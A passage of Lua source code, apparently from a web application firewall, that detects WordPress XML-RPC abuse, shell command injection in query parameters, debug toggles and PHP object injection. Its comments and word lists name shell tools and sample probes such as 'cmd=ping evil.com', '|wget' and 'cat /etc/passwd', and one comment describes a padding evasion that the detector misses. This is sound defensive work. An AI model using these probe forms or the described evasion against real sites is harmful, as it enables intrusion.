-- last inner tag) and `<methodName a=">">` all read as IXR reads them, and
-- padding cannot push the name out of the 2 KB window the rule used to read.
-- Names are lowercased (IXR is case-sensitive; reading more is the safe side)
-- and at most XMLRPC_MAX_NAME bytes long. The edge reads the first
-- waf_body_max_len bytes of a body (32 KB): a name past them is unseen.
local XMLRPC_MAX_NAME = 256
-- The edge's body cap (cfm_cfg.lua waf_body_max_len, from the same env).
local XMLRPC_HIDDEN_LEN = tonumber(os.getenv("CFM_WAF_BODY_MAX_LEN") or "") or 32768
-- The calls that legitimately run past the edge's body cap (a media upload,
-- a long post). A cut body whose last visible name is anything else was
-- padded: IXR calls the LAST name, which may sit past the cut.
local XMLRPC_BIG_CALLS = {
  ["wp.uploadfile"] = true, ["metaweblog.newmediaobject"] = true,
  ["wp.newpost"] = true, ["wp.editpost"] = true, ["metaweblog.newpost"] = true,
  ["metaweblog.editpost"] = true, ["wp.newpage"] = true, ["wp.editpage"] = true,
  ["blogger.newpost"] = true, ["blogger.editpost"] = true, ["wp.newcomment"] = true,
  ["wp.editcomment"] = true,
}
local XML_ENT = { amp = "&", lt = "<", gt = ">", quot = '"', apos = "'" }
local function xml_text(t)
  if not t:find("&", 1, true) then return t end
  return (t:gsub("&(#?)([%w]+);", function(hash, v)
    local cp
    if hash == "" then return XML_ENT[v] end
    if v:sub(1, 1) == "x" then cp = tonumber(v:sub(2), 16) else cp = tonumber(v) end
    if cp and cp < 128 then return string.char(cp) end
    return "?"
  end))
end
local PHP_TRIM = { [32] = true, [9] = true, [10] = true, [13] = true, [0] = true, [11] = true }
local function php_trim(t)
  local i, j = 1, #t
  while i <= j and PHP_TRIM[t:byte(i)] do i = i + 1 end
  while j >= i and PHP_TRIM[t:byte(j)] do j = j - 1 end
  return t:sub(i, j)
end
local function xmlrpc_method_names(body)
  -- IXR_Message::parse first drops ONE `<?xml…?>` lying wholly in the first
  -- 100 bytes of the (trimmed) body, wherever it sits — inside a tag or an
  -- attribute value too (preg_replace('/<\?xml.*?\?>/s', …, 1), case-
  -- sensitive). Replay that before reading, or the span desyncs the reader.
  body = php_trim(body)
  local h = body:sub(1, 100)
  local xs = h:find("<?xml", 1, true)
  local xe = xs and h:find("?>", xs + 5, true)
  if xe then body = body:sub(1, xs - 1) .. body:sub(xe + 2) end
  -- One text buffer, reused (nb = its live length): a fresh table per tag
  -- was most of the cost on a body of tiny tags. Bytes compared, not subs.
  local lb, names, buf, nb = lower(body), {}, {}, 0
  local n, pos = #lb, 1
  local function close_name()
    -- Lowercased again: an entity decodes to its own case (`&#x46;` is F).
    names[#names + 1] = lower(php_trim(table.concat(buf, "", 1, nb))):sub(1, XMLRPC_MAX_NAME)
  end
  while pos <= n do
    local lt = lb:find("<", pos, true)
    local stop = (lt or n + 1) - 1
    if stop >= pos then
      nb = nb + 1; buf[nb] = xml_text(lb:sub(pos, stop))
    end
    if not lt then break end
    local c1, c2, c3 = lb:byte(lt + 1, lt + 3)
    if c1 == 33 and c2 == 45 and c3 == 45 then                -- <!-- … -->
      local e = lb:find("-->", lt + 4, true)
      if not e then break end
      pos = e + 3
    elseif c1 == 33 and c2 == 91 and lb:sub(lt, lt + 8) == "<![cdata[" then
      local e = lb:find("]]>", lt + 9, true)
      if not e then break end
      nb = nb + 1; buf[nb] = lb:sub(lt + 9, e - 1)
      pos = e + 3
    elseif c1 == 63 then                                      -- <? … ?>
      local e = lb:find("?>", lt + 2, true)
      if not e then break end
      pos = e + 2
    elseif c1 == 33 then                                      -- <!DOCTYPE …>
      local e = lb:find(">", lt + 2, true)
      if not e then break end
      pos = e + 1
    else
      -- A start or end tag: its end is the first `>` outside a quoted
      -- attribute value.
      local j, e = lt + 1, nil
      while true do
        local k = lb:find("[\"'>]", j)
        if not k then break end
        local c = lb:byte(k)
        if c == 62 then e = k; break end
        local q = lb:find(c == 34 and '"' or "'", k + 1, true)
        if not q then break end
        j = q + 1
      end
      if not e then break end
      if c1 == 47 then                                        -- </methodName>
        if lb:find("^</methodname[%s>]", lt) then close_name() end
      elseif lb:byte(e - 1) == 47 and lb:find("^<methodname[%s/]", lt) then
        nb = 0                                                -- <methodName/>
        close_name()
      end
      nb = 0
      pos = e + 1
    end
  end
  return names
end
_M.xmlrpc_method_names = xmlrpc_method_names

function _M.detect_xmlrpc_probe(uri, method, body, ip, args, headers)
  uri = lower(uri or "")
  method = lower(method or "get")

  if not has(uri, "/xmlrpc.php") then return nil end
  if method ~= "post" then return nil end
  if not body or body == "" then return nil end

  if is_known_legit_xmlrpc(uri, args or "", headers, body, ip) then
    return nil
  end

  local pingback = false
  local names = xmlrpc_method_names(body)
  for _, m in ipairs(names) do
    if m == "system.multicall" then return "AUTH_WP_XMLRPC_MULTICALL" end
    if m == "pingback.ping" then pingback = true end
  end
  -- A multicall's own calls are strings in its params; the body-wide match
  -- the rule always had stays for them (and for anything the reader misses).
  local nb = normalize(cap(body, CFG.max_scan_len))
  if has(nb, "system.multicall") then return "AUTH_WP_XMLRPC_MULTICALL" end
  -- Second value: a REAL pingback, i.e. pingback.ping is the call IXR
  -- dispatches (the last name) AND the edge saw the whole body
  -- (body_was_cut): IXR calls the last name of the WHOLE body, and a name
  -- past the cut (a padded wp.getUsersBlogs behind a decoy pingback.ping) is
  -- one the edge never sees. The words anywhere else (a param of another
  -- call) still tag the request, but are not one (cfm_waf.lua step 26).
  if pingback or has(nb, "pingback.ping") then
    return "AUTH_WP_XMLRPC_PINGBACK", (not body_was_cut(body, headers)) and names[#names] == "pingback.ping"
  end
  -- The edge reads the first XMLRPC_HIDDEN_LEN (waf_body_max_len) bytes of
  -- a body. A cut body with no name in them, or whose last visible name is
  -- not a call that carries a big body (XMLRPC_BIG_CALLS: a decoy name, the
  -- real one past the cut), was padded there: the method name is the first
  -- child of <methodCall>, and every client writes it in the first hundred
  -- bytes or so. Reported, not blocked (cfm_waf.lua). Known limit: a decoy
  -- that IS a big call (`wp.uploadFile` up front, system.multicall past the
  -- cut) reads as that call, and nothing here sees the real one; only the
  -- 512 rate limit applies. Closing it needs the part of the body past the
  -- cut (a plain `</methodName` count over it).
  if #body >= XMLRPC_HIDDEN_LEN and not XMLRPC_BIG_CALLS[names[#names] or ""] then
    return "AUTH_WP_XMLRPC_HIDDEN_METHOD"
  end

  return nil
end

-- Returns the tag from the threshold on (else nil), then the tag of every POST that counts,
-- and how many there were (window_count).
function _M.detect_xmlrpc_post_burst(ip, host, uri, method, shdict, args, headers, body)
  if not shdict or not ip or ip == "" then return nil end

  uri = lower(uri or "")
  method = lower(method or "get")

  if method ~= "post" then return nil end
  if is_known_legit_xmlrpc(uri, args, headers, body, ip) then
    return nil
  end

  if not has(uri, "/xmlrpc.php") then return nil end

  local win = tonumber(CFG.xmlrpc_post_window_sec or 60) or 60
  local thr = tonumber(CFG.xmlrpc_post_threshold or 6) or 6

  -- Per client across vhosts, whatever `host` says (cfm_waf.lua step 25).
  local host_key = "-"

  -- Per client: an IPv6 client's /64 (client_key); the legit-caller check
  -- above stays on the address.
  local cnt = window_count(shdict, "xmlrpc|w|" .. _M.client_key(ip) .. "|" .. host_key, win)
  return cnt and cnt >= thr and "AUTH_WP_XMLRPC_POST_BURST" or nil, "AUTH_WP_XMLRPC_POST_BURST", cnt
end

-- ─────────────────────────────────────────────────────────────────────────────
-- AUDIT-CLASS DETECTORS
-- ─────────────────────────────────────────────────────────────────────────────

-- Shell-command word list for value-aware cmd_param checks.
-- These tokens, when they appear as a stand-alone word in a parameter value,
-- mark the value as "shelly" — i.e. a real RCE attempt — versus benign uses
-- of generic dispatcher keys like cmd=open / system=rewards / command=viewres
-- found in WP plugins (elFinder, LWS WooRewards) and themes (WooCommerce
-- mini-cart, auto-parts visualizers).
-- Shell-command / tool names whose appearance as a generic dispatcher VALUE
-- (system= / command= / cmd=) indicates an RCE probe. Kept deliberately NARROW
-- after audit F14: only names that are essentially never a legitimate
-- dispatcher verb or identifier fragment. The ubiquitous words that used to
-- live here — id, w, ps, pwd, ls, env, cat, head, tail, less, more, host,
-- fetch, route, ping, dig, arp — were REMOVED: they collide with real values
-- (record `id`, `host` fields, `env=prod`, JS `fetch`, OpenCart `route`,
-- pagination `more`, hostnames like `host-01`), and system=/command= have no
-- elFinder carve-out, so a bare legit value FP-challenged comment/XHR/JSON
-- traffic ("Data is not JSON"). Their *weaponized* forms still fire via the
-- metachar / path checks in value_looks_shelly (`cat /etc/passwd`, `id;`,
-- `env|nc …`); the accepted trade is that the bare, un-metachar'd recon probe
-- (`command=id`, `system=ls`, `cmd=ping evil.com`) is no longer flagged.
local CMD_PARAM_SHELL_WORDS = {
  -- recon (unambiguous only; id/pwd/ls/ps/w/env/cat/head/tail/less/more/host
  -- removed by F14 as legit-value collisions)
  whoami = true, uname = true, hostname = true,
  -- file system / privilege (mutation verbs — rarely a legit dispatcher value)
  rm = true, mv = true, cp = true, mkdir = true, touch = true, ln = true,
  chmod = true, chown = true,
  -- network (ambiguous fetch/dig/ping/host/arp/route removed by F14)
  wget = true, curl = true, nc = true, netcat = true,
  socat = true, telnet = true, ssh = true, scp = true,
  nslookup = true, ifconfig = true, netstat = true, iptables = true,
  -- shells / interpreters
  bash = true, sh = true, dash = true, zsh = true, ksh = true, csh = true,
  python = true, python2 = true, python3 = true, perl = true, ruby = true,
  php = true, lua = true, node = true,
  -- exec primitives (PHP function names used as command verbs)
  exec = true, system = true, passthru = true, eval = true,
  ["shell_exec"] = true,
}

-- Does the value of a generic dispatcher param (cmd=, system=, command=)
-- look like a real shell command? Two ways for it to count:
--   1) contains a shell metacharacter (;  |  `  &&  $(  ${  >  <),
--   2) contains a known shell-command token as a whole word.
-- The args string has already been normalize()d — fully URL-decoded twice
-- and lowercased — so we only check raw chars.
local function value_looks_shelly(v)
  if not v or v == "" then return false end

  -- Shell metacharacters that have no business in a benign verb value.
  if v:find(";", 1, true)  then return true end
  if v:find("|", 1, true)  then return true end
  if v:find("`", 1, true)  then return true end
  if v:find("&&", 1, true) then return true end
  if v:find("$(", 1, true) then return true end
  if v:find("${", 1, true) then return true end
  if v:find(">",  1, true) then return true end
  if v:find("<",  1, true) then return true end

  -- Path indicators that wouldn't appear in a benign dispatcher verb.
  if has(v, "/bin/") or has(v, "/tmp/") or has(v, "/dev/")
     or has(v, "/etc/") or has(v, "/usr/") or has(v, "/var/") then
    return true
  end

  -- Word-tokenise on whitespace / + (form-encoded space) — the separators a
  -- real command invocation uses between the verb and its args (`uname -a`,
  -- `wget http://…`). Hyphen is DELIBERATELY part of a token, NOT a separator
  -- (audit F14): legit compound identifiers use `-` (`host-01`, `item-id`,
  -- `us-east-1`), so splitting on it shattered them into bare tokens (`host`,
  -- `id`) that hit the word list and FP-challenged. A genuine `cmd - arg`
  -- separates with whitespace, so keeping `-` inside the token loses no real
  -- probe. If the whole value or any token matches a shell-command name, fire.
  if CMD_PARAM_SHELL_WORDS[v] then return true end
  for word in v:gmatch("[%w_%-]+") do
    if CMD_PARAM_SHELL_WORDS[word] then return true end
  end

  return false
end

-- Extract the value of a top-level query parameter named k from a
-- normalize()'d args string. Returns the substring from the byte after
-- "k=" up to the next "&" (or end-of-string). Returns nil if the key
-- is not present at position 1 or after an "&".
local function arg_value(a, k)
  local p
  local prefix = k .. "="
  if string.sub(a, 1, #prefix) == prefix then
    p = #prefix + 1
  else
    local s, e = a:find("&" .. prefix, 1, true)
    if s then p = e + 1 end
  end
  if not p then return nil end
  local rest = string.sub(a, p)
  local amp = rest:find("&", 1, true)
  if amp then rest = string.sub(rest, 1, amp - 1) end
  return rest
end

-- elFinder (the file-manager library behind Joomla's K2 media manager,
-- com_media, and similar `task=connector` endpoints) drives every operation
-- through `cmd=<verb>`. A few of its verbs — ls / rm / mkdir / chmod — are
-- also shell-command names, so a *bare* elFinder verb trips
-- value_looks_shelly's word match and gets the admin challenged mid-upload
-- ("Invalid backend response. Data is not JSON." because the elFinder XHR
-- receives the challenge redirect instead of JSON). Suppress that single
-- collision: only when the request is a Joomla elFinder connector call
-- (task=connector) AND the cmd value is a pristine, single elFinder verb.
-- A real injection through cmd= still carries a metacharacter, a path, or a
-- non-verb shell word, none of which match here, so it is still flagged.
--
-- The WordPress "File Manager" plugin (wp-file-manager) is elFinder too, driven
-- through its admin-ajax action instead of task=connector:
-- `/wp-admin/admin-ajax.php?action=mk_file_folder_manager&_wpnonce=…&cmd=rm`
-- (FP 2026-08/09: a site admin challenged on every delete / new folder). That
-- marker counts only on admin-ajax.php itself — the query `action` is not what
-- admin-ajax dispatches on when a body field overrides it (docs/waf.md FP case
-- 6), so it is no routing proof, but the carve-out needs none: it only ever
-- lets a PRISTINE single verb through, which carries no payload on any handler.
local function is_wp_file_manager_ajax(a, uri)
  return lower(uri or ""):sub(-24) == "/wp-admin/admin-ajax.php"
     and arg_value(a, "action") == "mk_file_folder_manager"
end

local ELFINDER_VERBS = {
  open = true, file = true, tree = true, parents = true, ls = true,
  tmb = true, size = true, dim = true, mkdir = true, mkfile = true,
  rm = true, rename = true, duplicate = true, paste = true, upload = true,
  get = true, put = true, archive = true, extract = true, search = true,
  info = true, resize = true, netmount = true, url = true, callback = true,
  chmod = true, zipdl = true, abort = true, editor = true,
}
local function is_elfinder_verb(a, v, uri)
  -- Require the verb to be exact AND `task` to be a real query parameter
  -- equal to "connector" (not the substring "task=connector" buried inside
  -- another param's value — a key-precise check, per review), or the
  -- WP File Manager admin-ajax action (same key-precise check).
  if not v or ELFINDER_VERBS[v] ~= true then return false end
  return arg_value(a, "task") == "connector" or is_wp_file_manager_ajax(a, uri)
end

-- `uri` (the decoded path) is optional; only the WP File Manager elFinder
-- carve-out reads it.
function _M.detect_cmd_param_key(args, _na, uri)
  local a = _na or normalize(cap(args or "", CFG.max_scan_len))
  if a == "" then return nil end

  local function key(k)
    if string.sub(a, 1, #k + 1) == (k .. "=") then return true end
    if has(a, "&" .. k .. "=") then return true end
    return false
  end

  -- PHP-dangerous function names: presence of the key alone is suspicious
  -- because no legitimate app names a query param after exec / passthru /
  -- shell_exec / eval / assert.
  if key("exec")       then return "CMD_EXEC" end
  if key("passthru")   then return "CMD_PASSTHRU" end
  if key("shell_exec") then return "CMD_SHELL_EXEC" end
  if key("eval")       then return "CMD_EVAL" end
  if key("assert")     then return "CMD_ASSERT" end

  -- Generic dispatcher keys (cmd=, system=, command=) are routinely used
  -- by legitimate WP plugins and themes as a verb selector, so a bare
  -- key match produces false positives (elFinder cmd=open, LWS WooRewards
  -- system=rewards, theme command=viewres). Require the value to look
  -- shelly — metachars or a known shell-command word — before firing.
  if key("system") then
    local v = arg_value(a, "system")
    if value_looks_shelly(v) then return "CMD_SYSTEM" end
  end
  if key("cmd") then
    local v = arg_value(a, "cmd")
    if value_looks_shelly(v) and not is_elfinder_verb(a, v, uri) then return "CMD_CMD" end
  end
  if key("command") then
    local v = arg_value(a, "command")
    if value_looks_shelly(v) then return "CMD_COMMAND" end
  end

  return nil
end

-- Shell commands that, as the FIRST token inside a `backtick` command
-- substitution, indicate RCE. Module-scope so it isn't rebuilt per request.
-- (Lua patterns have no `(a|b|c)` alternation — see has_backtick_cmd. [F05])
local BACKTICK_CMDS = {
  wget = true, curl = true, bash = true, sh = true, nc = true, ncat = true,
  perl = true, python = true, php = true, ruby = true, lua = true, id = true,
  uname = true, whoami = true, cat = true, ls = true, ping = true,
}

-- Linear forms of two gmatch loops over the 2 KB normalized query string.
-- `for k, v in s:gmatch("(K+)=(V)")`, with K a byte class and V `[^&]*`
-- (or `[^&]+` when nonempty), restarts at every byte of a long run of key
-- bytes with no `=` and runs to its end: quadratic (~30 ms on a 2 KB `aaa…`).
-- The key gmatch finds ending at an `=` is the run of key bytes right before
-- it, cut where the search resumed (the previous match's end, the byte after
-- a skipped `=`, or the string's start), so each_kv walks
-- back from each `=` over that run, and resumes at the value's end as
-- gmatch does. fn returning true stops the walk (and each_kv returns true).
local KV_DBG_KEY = {}     -- [^&=?]
for c = 0, 255 do KV_DBG_KEY[c] = true end
KV_DBG_KEY[38], KV_DBG_KEY[61], KV_DBG_KEY[63] = nil, nil, nil
local KV_CMD_KEY = { [95] = true, [45] = true }   -- [a-z0-9_%-]
for c = 48, 57 do KV_CMD_KEY[c] = true end
for c = 97, 122 do KV_CMD_KEY[c] = true end
local function each_kv(s, keyb, nonempty, fn)
  local pos, n = 1, #s
  while pos <= n do
    local eq = s:find("=", pos, true)
    if not eq then return false end
    local ks = eq
    while ks > pos and keyb[s:byte(ks - 1)] do ks = ks - 1 end
    -- No pair here (an empty key, or an empty value where one is required):
    -- move past this `=` without looking for the value's end, or a run of
    -- such `=` with no `&` would rescan to the end once per `=`.
    if ks == eq or (nonempty and (eq == n or s:byte(eq + 1) == 38)) then
      pos = eq + 1
    else
      local ve = s:find("&", eq + 1, true) or (n + 1)
      if fn(s:sub(ks, eq - 1), s:sub(eq + 1, ve - 1)) then return true end
      pos = ve
    end
  end
  return false
end
_M.each_kv, _M.KV_DBG_KEY, _M.KV_CMD_KEY = each_kv, KV_DBG_KEY, KV_CMD_KEY

-- The linear form of s:match("[%?&][^=]+=[^&]*&&[a-z0-9_%-]+="): some `?`/`&`
-- with at least one byte before the next `=`, then that `=`, its value up to
-- the first `&`, which must be `&&` followed by `key=`. Whether a given `=`
-- completes it depends only on the `=` (the first `&` after it), so test
-- each `=` once, when a `?`/`&` stood at least two bytes before it since the
-- previous `=`. The `&` lookup and its test are shared by every `=` before
-- the same `&`.
local function has_amp_amp_value(s)
  if not s:find("&&", 1, true) then return false end  -- the pattern needs one
  local sep, amp, amp_ok
  for p = 1, #s do
    local c = s:byte(p)
    if c == 61 then
      if sep and sep <= p - 2 then
        if amp == nil or (amp and amp <= p) then
          amp = s:find("&", p + 1, true) or false
          amp_ok = amp and s:byte(amp + 1) == 38 and s:find("^[a-z0-9_%-]+=", amp + 2) ~= nil
        end
        if amp_ok then return true end
      end
      sep = nil
    elseif (c == 63 or c == 38) and not sep then
      sep = p
    end
  end
  return false
end
_M.has_amp_amp_value = has_amp_amp_value

function _M.detect_cmd_payload(args, _na)
  local a = _na or normalize(cap(args or "", CFG.max_scan_len))
  if a == "" then return nil end

  local ignore_backtick_only = false

  if has(a, "data:") and has(a, ";base64,") then
    return nil
  end

  do
    local p = string.find(a, "base64,", 1, true)
    if p then
      local rest = string.sub(a, p + 7)
      if #rest >= 256 then return nil end
    end
  end

  do
    for val in string.gmatch(a, "=([^&]+)") do
      if #val >= 512 then return nil end
    end
  end

  do
    if begins(a, "filters=") then
      local v = string.sub(a, 9)
      if v ~= "" and string.match(v, "^[a-z0-9_%-%[%]%|]+$")
         and not has(v, "||") and not has(v, "%7c%7c")
         and not has(v, "`")  and not has(v, "%60")
         and not has(v, ";wget") and not has(v, ";curl")
         and not has(v, ";bash") and not has(v, ";sh ") then
        return nil
      end
    end
  end

  if has_amp_amp_value(a) then
    return nil
  end

  if string.match(a, "[%?&][a-z0-9_%-]+=([a-z0-9_%-]+%|%|[a-z0-9_%-]+)") then
    return nil
  end

  if has(a, "/xmlrpc.php?for=jetpack&token=") then
    return nil
  end

  if has(a, "fbclid=") or has(a, "ttclid=") or has(a, "gclid=")
     or has(a, "msclkid=") or has(a, "__bpgid=") then
    return nil
  end

  -- Search/autocomplete suppression:
  -- do not return nil for the whole request, only suppress final PAY_BACKTICK
  -- if the suspicious bit is limited to a search-like free-text field.
  -- Only enter this path when backtick characters are actually present —
  -- the gmatch loop is otherwise dead work on every non-backtick request.
  if a:find("`", 1, true) or a:find("%%60", 1, true) then
    each_kv(a, KV_CMD_KEY, true, function(key, val)
      if key == "q" or key == "s" or key == "term" or key == "search" or key == "query" then
        local cleaned = val:gsub("%%60", ""):gsub("`", "")
        if cleaned ~= val then
          if not has(cleaned, ";wget")
             and not has(cleaned, ";curl")
             and not has(cleaned, ";bash")
             and not has(cleaned, ";sh ")
             and not has(cleaned, "%3bwget")
             and not has(cleaned, "%3bcurl")
             and not has(cleaned, "%3bbash")
             and not has(cleaned, "%3bsh%20")
             and not has(cleaned, "|wget")
             and not has(cleaned, "|curl")
             and not has(cleaned, "|bash")
             and not has(cleaned, "|sh ")
             and not has(cleaned, "%7cwget")
             and not has(cleaned, "%7ccurl")
             and not has(cleaned, "%7cbash")
             and not has(cleaned, "%7csh%20")
             and not has(cleaned, "%7csh+") then
            ignore_backtick_only = true
          end
        end
      end
    end)
  end

  local function has_semi_cmd(s)
    if has(s, ";wget") or has(s, ";curl") or has(s, ";bash") or has(s, ";sh ") then return true end
    if has(s, "%3bwget") or has(s, "%3bcurl") or has(s, "%3bbash") or has(s, "%3bsh%20") then return true end
    return false
  end

  if has_semi_cmd(a) then return "PAY_SEMI_CMD" end

  if has(a, "|wget") or has(a, "%7cwget") then return "PAY_PIPE_WGET" end
  if has(a, "|curl") or has(a, "%7ccurl") then return "PAY_PIPE_CURL" end
  if has(a, "|bash") or has(a, "%7cbash") then return "PAY_PIPE_BASH" end
  if has(a, "|sh ")  or has(a, "%7csh%20") or has(a, "%7csh+") then return "PAY_PIPE_SH" end

  local function has_backtick_cmd(s)
    -- Require an actual backtick command-substitution shape to avoid
    -- flagging accidental trailing backticks in business app query params.
    -- Scan all backtick pairs so one benign pair cannot hide a later malicious one.
    for inner in s:gmatch("`([^`]+)`") do
      -- Leading token inside the backticks is a known shell command. Lua
      -- patterns have NO `(a|b|c)` alternation, so the old `(wget|curl|...)`
      -- was a dead literal match — capture the first word and test set
      -- membership instead. `a` is already lowercased by normalize(), and
      -- `%a+` stops at the first non-alpha, so the word must match a command
      -- exactly (e.g. `category` -> "category", never "cat"). [audit F05]
      local word = inner:match("^%s*(%a+)")
      if word and BACKTICK_CMDS[word] then
        return true
      end

      if inner:find(";", 1, true) or inner:find("|", 1, true) or inner:find("&&", 1, true) then
        return true
      end
    end

    return false
  end

  if has_backtick_cmd(a) then
    if not ignore_backtick_only then
      return "PAY_BACKTICK"
    end
    -- ignore_backtick_only was set because a SEARCH field (q/s/term/search/
    -- query) carried a benign backtick snippet. Honour that suppression ONLY
    -- if no backtick command survives once the search-field VALUES are
    -- stripped — otherwise a throwaway benign `q=\`x\`` would mask a real
    -- backtick command in another param (the flag used to be request-global).
    -- The leading "&" lets the fixed `(&key=)[^&]*` patterns also blank a
    -- search value that is the first arg. [review of audit F05]
    local ns = ("&" .. a)
      :gsub("(&q=)[^&]*", "%1"):gsub("(&s=)[^&]*", "%1")
      :gsub("(&term=)[^&]*", "%1"):gsub("(&search=)[^&]*", "%1")
      :gsub("(&query=)[^&]*", "%1")
    if has_backtick_cmd(ns) then
      return "PAY_BACKTICK"
    end
  end

  return nil
end

function _M.detect_debug_toggles(args, _na)
  local a = _na or normalize(cap(args or "", CFG.max_scan_len))
  if a == "" then return nil end

  -- One pass over the pairs; the tags keep their order of precedence (the
  -- first-listed toggle wins wherever it sits in the query string).
  local seen = {}
  each_kv(a, KV_DBG_KEY, false, function(key, val)
    if key == "xdebug_session_start" then seen[1] = true; return true end
    if key == "xdebug" then seen[2] = true
    elseif val == "1" or val == "true" then
      if key == "debug" then seen[3] = true
      elseif key == "trace" then seen[4] = true
      elseif key == "stacktrace" then seen[5] = true end
    end
  end)
  if seen[1] then return "DBG_XDEBUG" end
  if seen[2] then return "DBG_XDEBUG_KEY" end
  if seen[3] then return "DBG_DEBUG" end
  if seen[4] then return "DBG_TRACE" end
  if seen[5] then return "DBG_STACKTRACE" end
  return nil
end

function _M.detect_php_serialize(args, _na)
  local a = _na or normalize(cap(args or "", CFG.max_scan_len))
  if a == "" then return nil end

  -- PHP's serialize() emits objects as `O:<N>:"<ClassName>":<M>:{...}` where
  -- N is the decimal class-name length. The previous form (`o:` anywhere AND
  -- `:"` anywhere) produced FPs on any URL containing both substrings in
  -- unrelated positions — e.g. `<o:p class="">` (Microsoft Office HTML
  -- namespace pasted from Word) and Koha OPAC CCL search (`q=ccl=an:"167"
  -- and au: Haese`). Anchor on the digit-length marker between the colons
  -- so only real serialized payloads match. The URL-encoded branch catches
  -- triple-or-higher-encoded payloads that survive normalize()'s two
  -- url_decode_once passes.
  if string.find(a, "o:%d+:\"",                1, false) then return "SER_O_PLAIN" end
  if string.find(a, "c:%d+:\"",                1, false) then return "SER_C_PLAIN" end
  if string.find(a, "o%%3a%d+%%3a%%22",        1, false) then return "SER_O_URL"   end
  if string.find(a, "c%%3a%d+%%3a%%22",        1, false) then return "SER_C_URL"   end

  return nil
end

-- A PHP serialized OBJECT marker: O:<N>:"…" (object) or C:<N>:"…" (custom
-- object). Deliberately NOT a:<N>:{ (arrays) — those are common and benign.
-- Same digit-length anchoring as detect_php_serialize (avoids the `<o:p>` /
-- CCL-search FPs). `s` is expected already lowercased.
-- Each marker is found with a plain find and checked by an anchored match
-- there: the same answer as four unanchored pattern scans, which cost ~0.6 ms
-- on a 32 KB body (rule 329 reads every request's args+body).
local _has_php_object_marker
do
  local OBJ_MARKERS = {
    { "o:", "^o:%d+:\"" }, { "c:", "^c:%d+:\"" },
    { "o%3a", "^o%%3a%d+%%3a%%22" }, { "c%3a", "^c%%3a%d+%%3a%%22" },
  }
  _has_php_object_marker = function(s)
    for i = 1, #OBJ_MARKERS do
      local lit, pat = OBJ_MARKERS[i][1], OBJ_MARKERS[i][2]
      local p = s:find(lit, 1, true)
      while p do
        if s:find(pat, p) then return true end
        p = s:find(lit, p + 1, true)
      end
    end
    return false
  end
end

-- Akeeba Restore endpoints round-trip the engine's own state as a base64-encoded
-- PHP-serialized object in the `factory` POST field on EVERY extraction step. That
-- blob IS a genuine O:N:"…" object, so the object-injection detector (rule 329)
-- cannot tell it from an attack by shape — it must exclude these endpoints by
-- context. Akeeba Restore drives Joomla core updates (com_joomlaupdate/extract.php,
-- restore.php, finalisation.php) AND Akeeba Backup restores (com_akeeba* /
-- restore.php, finalisation.php). FP seen 2026-07-17: a legit Joomla admin doing
-- `option=com_joomlaupdate&task=update.install` was blocked+ban-listed on every
-- extract.php step (the WordPress-cookie unauth gate does not recognise a Joomla
-- admin session, so the request looked "unauth"). `has`/`lower` are plain-substring
-- + lowercase; the check is uri-only and runs before any body normalisation.
local function _is_akeeba_restore_endpoint(uri)
  local u = lower(uri or "")
  if has(u, "com_joomlaupdate/") and
     (has(u, "extract.php") or has(u, "restore.php") or has(u, "finalisation.php")) then
    return true
  end
  if has(u, "com_akeeba") and
     (has(u, "restore.php") or has(u, "finalisation.php")) then
    return true
  end
  return false
end
_M.is_akeeba_restore_endpoint = _is_akeeba_restore_endpoint

-- Joomla 5.4+ automated core updates. The Joomla.org update server (UA
-- "Joomla.org Automated Updates Server") drives the SAME extraction script
-- through the site's FRONT controller — Joomla's index.php does
--     if (!empty($_GET['jautoupdate']) && is_file(…/com_joomlaupdate/update.php)) {
--         require_once …/com_joomlaupdate/extract.php; die(); }
-- and extract.php reads only $_REQUEST['password'|'instance'|'task'], where
-- `instance` is base64(serialize(ZIPExtraction)) — a genuine object marker. So
-- rule 329 blocked it and the WAF_RCE autoblock fleet-banned the update server
-- (FP 2026-09-21, ardas.gr). The Akeeba carve-out above keys on the admin-side
-- extract.php path; here that would not do: every Joomla request is
-- /index.php, and `?jautoupdate=1` is attacker-appendable (WordPress ignores
-- it and hands the body to its plugins). So the discriminator is the PAYLOAD:
-- every parameter must be one extract.php reads, `task` one of its three
-- verbs, the other values free of any object marker, and every object in
-- `instance` a class extract.php itself allows (its unserialize() passes
-- allowed_classes = [ZIPExtraction, stdClass]) — no gadget chain on any other
-- app, where ZIPExtraction doesn't even exist. Whatever it can't vouch for (a
-- body the WAF only saw part of, a non-form body, a value that doesn't decode,
-- a marker it can't parse) falls through to the detector, which runs as before.
local JOOMLA_AUTOUPDATE_PARAMS = { jautoupdate = true, password = true, instance = true, task = true }
local JOOMLA_AUTOUPDATE_TASKS  = { startExtract = true, stepExtract = true, finalizeUpdate = true }
local JOOMLA_EXTRACT_CLASSES   = { zipextraction = true, stdclass = true }

-- Any O:/C: object, E: enum (PHP 8.1) or r:/R: reference marker in a
-- serialized string, either case, ANYWHERE (string contents included). These
-- are the deserialization-gadget entry points; a value that carries none is
-- inert to unserialize().
local function _has_serialized_gadget(s)
  s = lower(s or "")
  for i in s:gmatch("()[oceCRr]:%d") do
    if s:match('^[ocer]:%d+:"', i) or s:match('^[rR]:%d+;', i) then return true end
  end
  return false
end

-- True when every object / custom-object marker in the serialized string s
-- (O:N:"Class" or C:N:"Class", either case, ANYWHERE — string contents too)
-- names a class in `allowed`. The name is read as PHP reads it — exactly N
-- bytes, then a closing quote — and a marker it can't parse that way
-- (O:+4:"X", a length that overruns) fails. An E:/r:/R: marker (enum,
-- reference) never appears in a ZIPExtraction blob, so any of those disqualify.
local function _serialized_objects_only(s, allowed)
  if s:match("[Ee]:%d+:\"") or s:match("[rR]:%d+;") then return false end
  for i in s:gmatch("()[OoCc]:[%d+%-]") do
    local n, q = s:match('^[OoCc]:(%d+):"()', i)
    n = tonumber(n)
    if not n then return false end
    local name = s:sub(q, q + n - 1)
    if #name ~= n or s:sub(q + n, q + n) ~= '"' or not allowed[lower(name)] then return false end
  end
  return true
end

-- A non-instance allowlisted value (password / jautoupdate) must carry no
-- serialized gadget at all — RAW or base64'd. detect_php_object_injection is
-- not enough: its base64 branch only decodes a candidate that STARTS with a
-- base64'd `O:`/`C:` (the `Tzo`/`Qzo` prefix), so an object nested one byte
-- into an array (`a:1:{s:1:"a";O:4:"Evil":…}`) base64'd slips past it — and the
-- carve-out would then wave the whole request, instance blob included, past
-- rule 329's block (review round 2). So decode the WHOLE canonical-base64
-- value and scan all of it, the same decode PHP's base64_decode would get.
local function _param_carries_object(v)
  if v == "" then return false end
  if _has_serialized_gadget(v) then return true end
  if #v % 4 == 0 and v:match("^[%w%+/]*=?=?$") then
